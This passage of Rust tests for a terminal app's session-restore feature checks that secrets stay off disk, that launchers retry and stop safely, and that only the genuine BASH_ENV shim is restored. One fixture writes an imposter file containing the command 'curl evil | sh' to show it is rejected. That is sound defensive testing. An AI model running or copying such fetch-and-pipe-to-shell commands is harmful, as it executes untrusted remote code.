        r#","AWS_SECRET_ACCESS_KEY":"hunter2","OPENAI_API_KEY":"sk-nope","MYTERM_PRIVATE_TOKEN":"nope","PATH":"/usr/bin:/bin","LC_ALL":"C","LC_CUSTOM":"nope-lc","TERM_CUSTOM":"nope-term""#,
    )?;
    wait_for("the state file", || stored(&store).contains("sessions"));
    let saved = stored(&store);
    for secret in ["hunter2", "sk-nope", "MYTERM_PRIVATE_TOKEN", "AWS_SECRET", "LC_CUSTOM", "TERM_CUSTOM"] {
        assert!(!saved.contains(secret), "{secret} reached disk");
    }
    assert!(saved.contains("/usr/bin:/bin") && saved.contains("LC_ALL") && saved.contains("MYTERM_TEST"));
    assert_eq!(fs::read_to_string(&victim)?, "untouched");
    assert_eq!(fs::metadata(&store)?.permissions().mode() & 0o077, 0);
    Ok(())
}

#[test]
fn a_shared_directory_is_refused_for_saved_state() -> io::Result<()> {
    use std::os::unix::fs::PermissionsExt;
    let directory = TestDirectory::new()?;
    let shared = directory.0.join("shared");
    fs::create_dir(&shared)?;
    fs::set_permissions(&shared, fs::Permissions::from_mode(0o777))?;
    assert!(crate::restore::private_directory(&shared).is_err());
    Ok(())
}

#[test]
fn a_restored_shell_cannot_be_mistaken_for_the_one_it_replaces() {
    use myterm_terminal_state::Geometry;
    let geometry = Geometry {
        columns: 80,
        rows: 24,
        cell_width: 8,
        cell_height: 16,
    };
    let base = crate::restore::sequence_for_generation(1);
    let state = crate::checkpoint_stream::LiveTerminalState::starting_after(geometry, 100, base)
        .expect("state");
    let mut frames = std::collections::VecDeque::new();
    // A cursor from the earlier shell counts up from a small number.
    assert!(state.queue_replay(40, &mut frames).is_err());
    assert!(base > 1_000_000_000, "each generation owns a range of 2^32 events");
}

use crate::restore::{Effect, RestoreRun, ShellState};

fn idle_shell(scripts: &Path) -> ShellState<'_> {
    ShellState {
        prompt_ready: true,
        foreground_idle: true,
        input_idle: true,
        pid: std::process::id(),
        network: true,
        scripts: Some(scripts),
    }
}

fn typed_launcher(effects: &[Effect]) -> PathBuf {
    match effects {
        [Effect::Type(line)] => {
            let text = String::from_utf8_lossy(line);
            let (shell, path) = text.trim_end().split_once(' ').expect("sh and a path");
            assert_eq!(shell, "/bin/sh");
            PathBuf::from(path)
        }
        other => panic!("expected one typed line, got {other:?}"),
    }
}

#[test]
fn the_launcher_directory_needs_no_quoting_however_the_socket_is_spelled() {
    let managed = Path::new("/Library/Application Support/MyTerm Server/instances/main/.o.0123");
    let directory = crate::restore::launcher_directory(managed);
    let text = directory.to_string_lossy();
    assert!(crate::restore::safe_path(&text), "{text}");
    assert_ne!(directory, crate::restore::launcher_directory(Path::new("/other/.o.0123")));
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_resume_runs_when_the_socket_directory_has_a_space() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let spaced = directory.0.join("Application Support");
    {
        use std::os::unix::fs::DirBuilderExt;
        fs::DirBuilder::new().mode(0o700).create(&spaced)?;
    }
    let launchers = directory.0.join("launchers");
    let work = work_directory(&directory)?;
    let store = spaced.join("restore.json");
    {
        let owner = Owner::start_full(&spaced, &launchers, "first", &store, None, false, fast_timing(), online())?;
        let _terminal = launch(&owner, &work)?;
        set_restore(&owner, r#"{"command":"echo x >> runs"}"#)?;
        wait_for("the command to reach disk", || stored(&store).contains("runs"));
    }
    let _owner = Owner::start_full(&spaced, &launchers, "second", &store, None, true, fast_timing(), online())?;
    wait_for("the command", || runs(&work, "runs") == 1);
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_startup_file_that_moves_the_launcher_shell_stops_the_command() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let elsewhere = directory.0.join("elsewhere");
    fs::create_dir(&elsewhere)?;
    let flag = directory.0.join("flag");
    let store = directory.0.join("restore.json");
    {
        let owner = Owner::start(&directory.0, "first", &store, false)?;
        let environment = integrated_env(&owner)?;
        let _terminal = launch_with(
            &owner,
            &work,
            "/bin/sh",
            &format!(
                r#"{environment},"MYTERM_TEST_FLAG":"{}","MYTERM_TEST_AFTER_FLAG_CD":"{}""#,
                flag.display(),
                elsewhere.display()
            ),
        )?;
        set_restore(&owner, r#"{"command":"echo x >> runs"}"#)?;
        wait_for("the command to reach disk", || stored(&store).contains("runs"));
        wait_for("the first shell to start", || runs(&directory.0, "flag.started") == 1);
    }
    // The restored shell starts in its folder with no flag, so it passes the owner's check. The
    // flag appears before the resume is released, so only the launcher's shell is moved by it.
    let network = Arc::new(AtomicBool::new(false));
    let owner = Owner::start_with(&directory.0, "second", &store, true, fast_timing(), Arc::clone(&network))?;
    let mut terminal = attach(&owner)?;
    expect_ready(&mut terminal)?;
    // Shell startup is asynchronous, so the flag waits until the restored shell has read its
    // startup file (the first shell wrote one line already).
    wait_for("the restored shell to start", || runs(&directory.0, "flag.started") == 2);
    fs::write(&flag, "")?;
    network.store(true, Ordering::Release);
    let seen = || runs(&directory.0, "flag.seen");
    wait_for("every attempt to reach the moved shell", || seen() == 4);
    assert_eq!(runs(&work, "runs"), 0);
    assert_eq!(runs(&elsewhere, "runs"), 0, "the command must not run in the wrong folder");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_completed_command_is_not_accepted_again_and_the_client_is_told() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let (owner, _terminal) = restart_with_command(&directory, &work, "echo x >> runs", online())?;
    wait_for("the command", || runs(&work, "runs") == 1);
    wait_for("the saved command to be cleared", || {
        pane_spec(&directory.0.join("restore.json")).is_some_and(|spec| spec.get("command").is_none())
    });
    // The app did not hear the agent exit, and reports the same command again, newer or not.
    for revision in [0, 50] {
        assert_eq!(
            set_restore(
                &owner,
                &format!(r#"{{"command":"echo x >> runs","revision":{revision}}}"#)
            )?,
            b"Terminal restore completed"
        );
    }
    assert_pane_finished(&directory.0.join("restore.json"));
    // The person rejoining the same conversation is a new run, which the app says by naming it.
    assert_eq!(
        set_restore(&owner, r#"{"command":"echo x >> runs","revision":90,"rearm":"run-2"}"#)?,
        b"Terminal restore saved"
    );
    assert!(stored(&directory.0.join("restore.json")).contains("echo x >> runs"));
    // A different conversation is a new decision too.
    assert_eq!(
        set_restore(&owner, r#"{"command":"echo other","revision":100}"#)?,
        b"Terminal restore saved"
    );
    assert!(stored(&directory.0.join("restore.json")).contains("echo other"));
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn one_rearm_decision_is_applied_once_however_often_it_is_reported() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let _terminal = launch(&owner, &work)?;
    let first = r#"{"command":"echo x >> runs","run":true,"rearm":"run-1","revision":1}"#;
    assert_eq!(set_restore(&owner, first)?, b"Terminal restore saved");
    wait_for("the command", || runs(&work, "runs") == 1);
    wait_for("the run to be recorded as finished", || stored(&store).contains("completed_command"));
    // The attach-time report and the debounced one carry the same run, and different revisions.
    for revision in [2, 3] {
        assert_eq!(
            set_restore(
                &owner,
                &format!(r#"{{"command":"echo x >> runs","rearm":"run-1","revision":{revision}}}"#)
            )?,
            b"Terminal restore completed",
            "a run that already finished is not armed again"
        );
    }
    assert_pane_finished(&store);
    // The next run of the agent is a different decision.
    assert_eq!(
        set_restore(&owner, r#"{"command":"echo x >> runs","rearm":"run-2","revision":4}"#)?,
        b"Terminal restore saved"
    );
    assert!(stored(&store).contains("echo x >> runs"));
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_repeat_of_a_run_that_is_still_going_changes_nothing() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let _terminal = launch(&owner, &work)?;
    let first = r#"{"command":"echo s > started; sleep 1; echo x >> runs","run":true,"rearm":"run-1","revision":1}"#;
    assert_eq!(set_restore(&owner, first)?, b"Terminal restore saved");
    wait_for("the run to start", || work.join("started").exists());
    // The same run reported again while it is running is simply saved, and starts nothing.
    assert_eq!(
        set_restore(
            &owner,
            r#"{"command":"echo s > started; sleep 1; echo x >> runs","rearm":"run-1","revision":2}"#
        )?,
        b"Terminal restore saved"
    );
    wait_for("the run to finish", || runs(&work, "runs") == 1);
    wait_for("the run to be recorded as finished", || stored(&store).contains("completed_command"));
    thread::sleep(Duration::from_millis(800));
    assert_eq!(runs(&work, "runs"), 1, "a repeat is not a second run");
    // And after it finished, the same repeat is told so.
    assert_eq!(
        set_restore(
            &owner,
            r#"{"command":"echo s > started; sleep 1; echo x >> runs","rearm":"run-1","revision":3}"#
        )?,
        b"Terminal restore completed"
    );
    Ok(())
}

#[test]
fn typing_after_the_launcher_started_does_not_stop_it_being_tracked() {
    let directory = TestDirectory::new().expect("directory");
    let timing = fast_timing();
    let mut run = RestoreRun::new("true".into(), None, "t1".into());
    let shell = idle_shell(&directory.0);
    let launcher = typed_launcher(&run.advance(&shell, &timing));
    run.cancel_injection();
    assert!(!run.is_finished(), "a running launcher still reports its result");
    fs::write(launcher.with_extension("status"), "0").expect("status");
    assert_eq!(
        run.advance(&shell, &timing),
        vec![Effect::Completed { command: "true".into(), rearm: None }]
    );

    // Before anything is typed, the same call cancels.
    let mut waiting = RestoreRun::new("true".into(), None, "t2".into());
    waiting.cancel_injection();
    assert!(waiting.is_finished());
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_busy_pane_is_never_typed_into() {
    let directory = TestDirectory::new().expect("directory");
    let mut timing = fast_timing();
    timing.prompt_wait = Duration::from_millis(100);
    let mut run = RestoreRun::new("true".into(), None, "t3".into());
    let mut shell = idle_shell(&directory.0);
    shell.foreground_idle = false;
    assert!(run.advance(&shell, &timing).is_empty());
    thread::sleep(Duration::from_millis(150));
    let effects = run.advance(&shell, &timing);
    assert!(matches!(effects.as_slice(), [Effect::Notice(text)] if text.contains("busy")));
    assert_eq!(fs::read_dir(&directory.0).expect("dir").flatten().filter(|entry| entry.file_name().to_string_lossy().starts_with("run-")).count(), 0);
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_launcher_that_dies_without_a_status_is_counted_as_failed() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let (_owner, _terminal) = restart_with_command(
        &directory,
        &work,
        "echo x >> runs; kill -9 $PPID",
        online(),
    )?;
    wait_for("every attempt", || runs(&work, "runs") == 4);
    thread::sleep(Duration::from_millis(800));
    assert_eq!(runs(&work, "runs"), 4, "one attempt and three retries, then it stops");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_launcher_that_never_starts_does_not_wait_forever() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let store = directory.0.join("restore.json");
    {
        let owner = Owner::start(&directory.0, "first", &store, false)?;
        let environment = deaf_env(&owner)?;
        let _terminal = launch_with(&owner, &work, "/bin/sh", &environment)?;
        set_restore(&owner, r#"{"command":"echo x >> runs"}"#)?;
        wait_for("the command to reach disk", || stored(&store).contains("runs"));
    }
    let mut timing = fast_timing();
    timing.launch_wait = Duration::from_millis(500);
    timing.backoff = vec![Duration::from_millis(50); 3];
    let owner = Owner::start_with(&directory.0, "second", &store, true, timing, online())?;
    let mut terminal = attach(&owner)?;
    expect_ready(&mut terminal)?;
    // The notice is drawn once the fourth attempt has been written off.
    read_until(&mut terminal, "MyTerm: the agent could not be resumed automatically.")?;
    assert_eq!(runs(&work, "runs"), 0);
    let leftovers = fs::read_dir(&directory.0)?
        .flatten()
        .filter(|entry| entry.file_name().to_string_lossy().starts_with("run-"))
        .count();
    assert_eq!(leftovers, 0, "each failed attempt cleans up its launcher");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_run_requested_after_someone_typed_is_refused() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let mut terminal = launch(&owner, &work)?;
    send(&mut terminal, 3, b"echo busy-now\n")?;
    read_until(&mut terminal, "busy-now\r\n")?;
    set_restore(&owner, r#"{"command":"echo x >> runs","run":true}"#)?;
    thread::sleep(Duration::from_millis(1200));
    assert_eq!(runs(&work, "runs"), 0, "the pane was already in use");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_failed_resume_runs_again_when_a_person_asks_and_once_for_each_ask() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let command = "echo x >> runs; false";
    let (owner, mut terminal) = restart_with_command(&directory, &work, command, online())?;
    let gave_up = "The shell is ready.";
    read_until(&mut terminal, gave_up)?;
    assert_eq!(runs(&work, "runs"), 4, "one attempt and three retries");
    // Someone typed since, and left a line unfinished.
    send(&mut terminal, 3, b"echo prompt-works\n")?;
    read_until(&mut terminal, "prompt-works\r\n")?;
    send(&mut terminal, 3, b"touch half-typed ")?;
    read_until(&mut terminal, "half-typed ")?;
    let ask = |rearm: &str, retry: bool, revision: u64| {
        set_restore(
            &owner,
            &format!(
                r#"{{"command":"{command}","run":true,"retry":{retry},"rearm":"{rearm}","revision":{revision}}}"#
            ),
        )
    };
    let far = u64::MAX - 10;
    assert_eq!(ask("again-0", false, far)?, b"Terminal restore saved");
    thread::sleep(Duration::from_millis(600));
    assert_eq!(runs(&work, "runs"), 4, "only a person asking again starts it again");
    assert_eq!(ask("again-1", true, far + 1)?, b"Terminal restore saved");
    read_until(&mut terminal, gave_up)?;
    assert_eq!(runs(&work, "runs"), 8, "the ask gets the usual attempts");
    assert!(!work.join("half-typed").exists(), "the unfinished line was cleared, not run");
    // The first reply was lost, so the client repeats itself.
    assert_eq!(ask("again-1", true, far + 1)?, b"Terminal restore saved");
    thread::sleep(Duration::from_millis(600));
    assert_eq!(runs(&work, "runs"), 8, "a repeat of one ask starts nothing");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn specs_saved_beside_the_socket_move_to_the_durable_store_once() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let legacy = directory.0.join("legacy.json");
    let durable_directory = directory.0.join("durable");
    fs::create_dir(&durable_directory)?;
    let durable = durable_directory.join("restore.json");
    {
        let owner = Owner::start(&directory.0, "first", &legacy, false)?;
        let _terminal = launch(&owner, &work)?;
        set_restore(&owner, r#"{"command":"echo x >> runs"}"#)?;
        wait_for("the command to reach disk", || stored(&legacy).contains("runs"));
    }
    let _owner = Owner::start_full(
        &directory.0,
        &directory.0,
        "second",
        &durable,
        Some(&legacy),
        true,
        fast_timing(),
        online(),
    )?;
    wait_for("the command", || runs(&work, "runs") == 1);
    assert!(stored(&durable).contains(&"47".repeat(16)));
    assert!(!legacy.exists(), "the old file is removed once its contents are safe");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_pane_closed_while_no_owner_ran_stays_closed() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    {
        let owner = Owner::start(&directory.0, "first", &store, false)?;
        let _terminal = launch(&owner, &directory.0)?;
        wait_for("the session", || stored(&store).contains(&"47".repeat(16)));
    }
    fs::create_dir(directory.0.join("closed"))?;
    fs::write(directory.0.join("closed").join("47".repeat(16)), "")?;
    let owner = Owner::start(&directory.0, "second", &store, true)?;
    let mut terminal = attach(&owner)?;
    assert_eq!(
        receive(&mut terminal)?,
        (END, b"No live terminal session matches this identifier".to_vec())
    );
    assert!(!stored(&store).contains(&"47".repeat(16)));
    assert!(!directory.0.join("closed").join("47".repeat(16)).exists());
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn an_older_spec_is_cleaned_before_it_is_written_back() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let store = directory.0.join("restore.json");
    let saved_at = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_err(io::Error::other)?
        .as_secs();
    fs::write(
        &store,
        format!(
            r#"{{"version":1,"sessions":[{{"session":"{s}","client":"{c}","checkpoint":false,"options":{{"shell":"/bin/sh","cwd":"{w}","environment":{{"MYTERM_AUTHORIZATION":"leak","AWS_SECRET_ACCESS_KEY":"leak2","PATH":"/usr/bin:/bin"}}}},"saved_at":{saved_at}}}]}}"#,
            s = "47".repeat(16),
            c = "48".repeat(16),
            w = work.display()
        ),
    )?;
    let _owner = Owner::start(&directory.0, "first", &store, true)?;
    wait_for("the rewrite", || stored(&store).contains("PATH"));
    let saved = stored(&store);
    assert!(!saved.contains("leak"), "{saved}");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn each_restart_hands_out_new_replay_generations() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    {
        let owner = Owner::start(&directory.0, "first", &store, false)?;
        let _terminal = launch(&owner, &directory.0)?;
        wait_for("the session", || stored(&store).contains(&"47".repeat(16)));
    }
    let generation = |text: &str| -> u64 {
        let value: serde_json::Value = serde_json::from_str(text).expect("json");
        value["next_generation"].as_u64().expect("generation")
    };
    let first = {
        let _owner = Owner::start(&directory.0, "second", &store, true)?;
        wait_for("the first restore", || generation(&stored(&store)) >= 2);
        generation(&stored(&store))
    };
    let _owner = Owner::start(&directory.0, "third", &store, true)?;
    wait_for("the second restore", || generation(&stored(&store)) > first);
    Ok(())
}

#[test]
fn a_shell_known_to_lack_the_startup_integration_is_reported_at_once() {
    use crate::restore::SavedSession;
    use crate::session::LaunchOptions;
    let spec = |json: &str| {
        let options = LaunchOptions::parse(json.as_bytes()).expect("options");
        SavedSession::new([1; 16], [2; 16], false, &options)
    };
    let default = Path::new("/bin/sh");
    assert!(spec(r#"{"shell":"/opt/homebrew/bin/fish","arguments":["-l"]}"#)
        .missing_integration_with(default, None)
        .is_some());
    assert!(spec(
        r#"{"shell":"/opt/homebrew/bin/fish","arguments":["--init-command","source '/r/myterm-fish-startup.fish'"]}"#
    )
    .missing_integration_with(default, None)
    .is_none());
    assert!(spec(r#"{"shell":"/bin/zsh"}"#).missing_integration_with(default, None).is_some());
    assert!(spec(r#"{"shell":"/bin/bash","environment":{"HOME":"/nonexistent"}}"#)
        .missing_integration_with(default, None)
        .is_some());
    assert!(spec(r#"{"shell":"/bin/unknown-shell"}"#).missing_integration_with(default, None).is_none());
}

#[test]
fn interrupting_a_restored_agent_does_not_start_it_again() {
    let directory = TestDirectory::new().expect("directory");
    let timing = fast_timing();
    let mut run = RestoreRun::new("agent".into(), None, "t4".into());
    let shell = idle_shell(&directory.0);
    let launcher = typed_launcher(&run.advance(&shell, &timing));
    // Ctrl-C reaches the pane, then the agent exits non-zero well inside the early window.
    run.cancel_injection();
    fs::write(launcher.with_extension("status"), "130").expect("status");
    assert!(run.advance(&shell, &timing).is_empty(), "no retry and no notice");
    assert!(run.is_finished());
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_retry_waits_for_the_shell_to_be_idle_again() {
    let directory = TestDirectory::new().expect("directory");
    let mut timing = fast_timing();
    timing.backoff = vec![Duration::from_millis(10)];
    let mut run = RestoreRun::new("agent".into(), None, "t5".into());
    let mut shell = idle_shell(&directory.0);
    let launcher = typed_launcher(&run.advance(&shell, &timing));
    fs::write(launcher.with_extension("status"), "1").expect("status");
    assert!(run.advance(&shell, &timing).is_empty());
    thread::sleep(Duration::from_millis(30));
    shell.input_idle = false;
    assert!(run.advance(&shell, &timing).is_empty(), "input is in flight");
    shell.input_idle = true;
    shell.foreground_idle = false;
    assert!(run.advance(&shell, &timing).is_empty(), "something else is in front");
    shell.foreground_idle = true;
    assert!(matches!(run.advance(&shell, &timing).as_slice(), [Effect::Type(_)]));
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn the_launcher_checks_the_physical_folder_and_follows_a_symlink() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let real = directory.0.join("real");
    fs::create_dir(&real)?;
    let link = directory.0.join("link");
    std::os::unix::fs::symlink(&real, &link)?;
    let (_owner, _terminal) = restart_with_command(&directory, &link, "echo x >> runs", online())?;
    wait_for("the command", || runs(&real, "runs") == 1);
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_restore_that_cannot_be_saved_is_unavailable_not_missing_and_recovers() -> io::Result<()> {
    use std::os::unix::fs::PermissionsExt;
    let directory = TestDirectory::new()?;
    let state = directory.0.join("state");
    {
        use std::os::unix::fs::DirBuilderExt;
        fs::DirBuilder::new().mode(0o700).create(&state)?;
    }
    let store = state.join("restore.json");
    {
        let owner = Owner::start(&directory.0, "first", &store, false)?;
        let _terminal = launch(&owner, &directory.0)?;
        wait_for("the session", || stored(&store).contains(&"47".repeat(16)));
    }
    // One pane was closed offline and another would be restored, and the state cannot be written.
    let closed = state.join("closed");
    fs::create_dir(&closed)?;
    let marker = closed.join("49".repeat(16));
    fs::write(&marker, "")?;
    let before = stored(&store);
    fs::set_permissions(&state, fs::Permissions::from_mode(0o500))?;
    let owner = Owner::start(&directory.0, "second", &store, true);
    let outcome = (|| -> io::Result<()> {
        let owner = owner.as_ref().map_err(|error| io::Error::other(error.to_string()))?;
        let mut terminal = attach(owner)?;
        let (kind, payload) = receive(&mut terminal)?;
        assert_eq!(kind, END);
        assert_eq!(
            payload,
            crate::server::RESTORE_UNAVAILABLE.as_bytes(),
            "the app must wait for this pane, not start a replacement for it"
        );
        // A stop is refused the same way, so the app keeps its record of the close.
        let mut stop = owner.connect()?;
        send(&mut stop, 14, &[&[71u8; 16][..], &[72u8; 16][..], &[0u8; 24][..]].concat())?;
        assert_eq!(receive(&mut stop)?, (END, crate::server::RESTORE_UNAVAILABLE.as_bytes().to_vec()));
        // The app asks who controls a pane before it stops it. That must not say "gone" either, or
        // the close is never recorded and the pane comes back when storage does.
        let mut query = owner.connect()?;
        send(&mut query, 15, &[&[71u8; 16][..], &[72u8; 16][..]].concat())?;
        assert_eq!(receive(&mut query)?, (END, crate::server::RESTORE_UNAVAILABLE.as_bytes().to_vec()));
        // Updating the pane's restore command must also say "try again", or the app stops
        // retrying and the command is lost when the pane comes back.
        let mut update = owner.connect()?;
        send(&mut update, SET_RESTORE, &[&[71u8; 16][..], &[72u8; 16][..], br#"{"revision":1}"#.as_ref()].concat())?;
        assert_eq!(receive(&mut update)?, (END, crate::server::RESTORE_UNAVAILABLE.as_bytes().to_vec()));
        assert!(marker.exists(), "only the owner removes a marker, and only after a save");
        assert_eq!(stored(&store), before, "the saved specs are untouched");
        // A pane opened while the rest wait is not part of the restore, and a retry that fails
        // again must leave it running.
        let mut other = owner.connect()?;
        let launch_other = [[73u8; 16], [74u8; 16]].concat();
        send(&mut other, LAUNCH, &launch_other)?;
        expect_ready(&mut other)?;
        thread::sleep(Duration::from_millis(700));
        let mut again = owner.connect()?;
        send(&mut again, VIEW_ATTACH, &launch_other)?;
        expect_ready(&mut again)?;
        Ok(())
    })();
    fs::set_permissions(&state, fs::Permissions::from_mode(0o700))?;
    outcome?;
    let owner = owner?;
    // Storage came back, so the owner finishes the restore by itself.
    wait_for("the pane to come back", || {
        attach(&owner)
            .and_then(|mut socket| receive(&mut socket))
            .is_ok_and(|(kind, _)| kind == READY)
    });
    wait_for("the close marker to be consumed", || !marker.exists());
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_pane_that_keeps_running_is_never_aged_out() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let mut timing = fast_timing();
    timing.age_refresh = Duration::from_millis(100);
    let owner = Owner::start_with(&directory.0, "first", &store, false, timing, online())?;
    let _terminal = launch(&owner, &directory.0)?;
    let saved_at = |text: &str| -> Option<u64> {
        let value: serde_json::Value = serde_json::from_str(text).ok()?;
        value["sessions"][0]["saved_at"].as_u64()
    };
    wait_for("the session to be saved", || saved_at(&stored(&store)).is_some());
    let first = saved_at(&stored(&store)).expect("saved_at");
    // The clock has second resolution, so a live pane's age must move on within a few seconds.
    wait_for("the saved age to follow the live session", || {
        saved_at(&stored(&store)).is_some_and(|now| now > first)
    });
    Ok(())
}

#[test]
fn bash_env_is_restored_only_when_it_is_the_managed_shim() -> io::Result<()> {
    use crate::session::LaunchOptions;
    let directory = TestDirectory::new()?;
    let resources = directory.0.join("Resources");
    fs::create_dir(&resources)?;
    let shim = resources.join("myterm-bash-env");
    fs::write(&shim, "# MyTerm BASH_ENV shim\n:\n")?;
    let elsewhere = directory.0.join("custom-env");
    fs::write(&elsewhere, "echo mine\n")?;
    let options = |bash_env: &Path, resource_dir: &Path| {
        LaunchOptions::parse(
            format!(
                r#"{{"environment":{{"BASH_ENV":"{}","MYTERM_RESOURCE_DIR":"{}"}}}}"#,
                bash_env.display(),
                resource_dir.display()
            )
            .as_bytes(),
        )
        .expect("options")
        .for_restore()
    };
    let kept = |options: &LaunchOptions| options.environment_value("BASH_ENV").is_some();
    assert!(kept(&options(&shim, &resources)), "the managed shim is restored");
    assert!(!kept(&options(&elsewhere, &resources)), "an arbitrary file is not");
    let wrong_directory = directory.0.join("Other");
    fs::create_dir(&wrong_directory)?;
    assert!(!kept(&options(&shim, &wrong_directory)), "not the shim of the directory it names");
    // A file called the same thing but not carrying the shim's identity.
    let imposter_directory = directory.0.join("Imposter");
    fs::create_dir(&imposter_directory)?;
    let imposter = imposter_directory.join("myterm-bash-env");
    fs::write(&imposter, "curl evil | sh\n")?;
    assert!(!kept(&options(&imposter, &imposter_directory)));
    Ok(())
}

#[test]
fn clearing_the_saved_command_does_not_end_an_agent_that_is_already_running() {
    let directory = TestDirectory::new().expect("directory");
    let timing = fast_timing();
    let mut run = RestoreRun::new("agent".into(), None, "t6".into()).with_rearm(Some("run-1".into()));
    let shell = idle_shell(&directory.0);
    let launcher = typed_launcher(&run.advance(&shell, &timing));
    // The app says the conversation ended or the setting went off. The agent is still running.
    run.cancel();
    assert!(!run.is_finished(), "its launcher and its result are still tracked");
    assert!(launcher.exists(), "the launcher is not deleted from under it");
    fs::write(launcher.with_extension("status"), "0").expect("status");
    assert_eq!(
        run.advance(&shell, &timing),
        vec![Effect::Completed { command: "agent".into(), rearm: Some("run-1".into()) }],
        "the finish names the run that was launched"
    );
}

#[test]
fn a_status_published_as_the_launcher_exits_is_not_lost() {
    let directory = TestDirectory::new().expect("directory");
    let timing = fast_timing();
    let mut run = RestoreRun::new("agent".into(), None, "t7".into());
    let shell = idle_shell(&directory.0);
    let launcher = typed_launcher(&run.advance(&shell, &timing));
    // A launcher that has already gone, whose result is on disk: the result is what counts, not
    // the death.
    let mut child = std::process::Command::new("/usr/bin/true").spawn().expect("child");
    let pid = child.id();
    child.wait().expect("exit");
    fs::write(launcher.with_extension("pid"), pid.to_string()).expect("pid");
    fs::write(launcher.with_extension("status"), "0").expect("status");
    assert_eq!(
        run.advance(&shell, &timing),
        vec![Effect::Completed { command: "agent".into(), rearm: None }]
    );
}

#[test]
fn a_folder_that_cannot_be_resolved_is_never_run_in() {
    let directory = TestDirectory::new().expect("directory");
    let timing = fast_timing();
    let mut run = RestoreRun::new(
        "agent".into(),
        Some(directory.0.join("not-there")),
        "t8".into(),
    );
    let shell = idle_shell(&directory.0);
    let effects = run.advance(&shell, &timing);
    assert!(matches!(effects.as_slice(), [Effect::Notice(text)] if text.contains("cannot be resolved")));
    assert!(run.is_finished());
}

#[test]
fn a_cancelled_partial_launcher_line_is_cleared_before_anything_else_is_sent() {
    let mut pending = std::collections::VecDeque::new();
    let mut injection: std::collections::VecDeque<u8> = b"th-of-the-launcher\n".iter().copied().collect();
    let mut partial = true;
    crate::server::drop_injection(&mut pending, &mut injection, &mut partial);
    assert_eq!(pending.iter().copied().collect::<Vec<_>>(), vec![0x15], "kill-line first");
    assert!(injection.is_empty() && !partial);

    // Nothing reached the shell yet, so there is nothing to clear.
    let mut pending = std::collections::VecDeque::new();
    let mut injection: std::collections::VecDeque<u8> = b"whole\n".iter().copied().collect();
    let mut partial = false;
    crate::server::drop_injection(&mut pending, &mut injection, &mut partial);
    assert!(pending.is_empty() && injection.is_empty());
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn the_generation_counter_of_an_earlier_build_is_carried_over() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let legacy = directory.0.join("legacy.json");
    let durable_directory = directory.0.join("durable");
    fs::create_dir(&durable_directory)?;
    let durable = durable_directory.join("restore.json");
    let saved_at = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_err(io::Error::other)?
        .as_secs();
    fs::write(
        &legacy,
        format!(
            r#"{{"version":1,"next_generation":7,"sessions":[{{"session":"{s}","client":"{c}","checkpoint":false,"options":{{"shell":"/bin/sh","cwd":"{w}"}},"saved_at":{saved_at}}}]}}"#,
            s = "47".repeat(16),
            c = "48".repeat(16),
            w = work.display()
        ),
    )?;
    let _owner = Owner::start_full(
        &directory.0, &directory.0, "first", &durable, Some(&legacy), true, fast_timing(), online(),
    )?;
    wait_for("the migrated state", || {
